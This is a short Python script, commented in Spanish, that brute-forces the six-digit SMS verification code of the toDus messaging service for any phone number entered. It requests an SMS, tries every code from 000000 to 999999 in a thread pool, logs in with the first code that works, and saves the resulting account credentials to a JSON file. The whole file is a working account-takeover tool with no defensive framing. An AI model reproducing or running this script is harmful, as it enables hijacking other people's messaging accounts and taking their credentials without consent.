"""Fuerza bruta del código SMS para toDus. Uso: python brute_sms.py"""
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from todus import AuthClient

auth = AuthClient()
ct = str(uuid.uuid4())          # mismo token en reserve y register

phone = input("Teléfono (8 dígitos): ").strip()

print("Solicitando SMS...", flush=True)
auth.reserve(phone, client_token=ct)
print("SMS solicitado. Iniciando brute force 000000 → 999999...", flush=True)

LOTE = 1
TOTAL = 1_000_000               # 000000 .. 999999


def intentar(code):
    """Prueba un código. Devuelve (code, creds) si acierta, None si falla."""
    try:
        creds = auth.register(phone, code, client_token=ct)
        if creds and creds.passwd:
            return code, creds
        return None
    except Exception:
        return None


resultado = None

with ThreadPoolExecutor(max_workers=LOTE) as pool:
    for inicio in range(0, TOTAL, LOTE):
        if resultado:
            break
        fin = min(inicio + LOTE, TOTAL)
        codes = [f"{i:06d}" for i in range(inicio, fin)]
        print(f"🔍 {codes[0]} ... {codes[-1]}", flush=True)

        futuros = [pool.submit(intentar, c) for c in codes]
        for f in as_completed(futuros):
            res = f.result()
            if res:
                resultado = res
                for ff in futuros:
                    ff.cancel()
                break

if resultado:
    code, creds = resultado
    print(f"✅ Código SMS: {code}", flush=True)
    auth.login(creds, force=True)
    creds.save("credenciales.json")
    print("Listo. Guardado en credenciales.json")
    print("Usuario:", creds.username)
else:
    print("❌ No se encontró código válido en 000000-999999")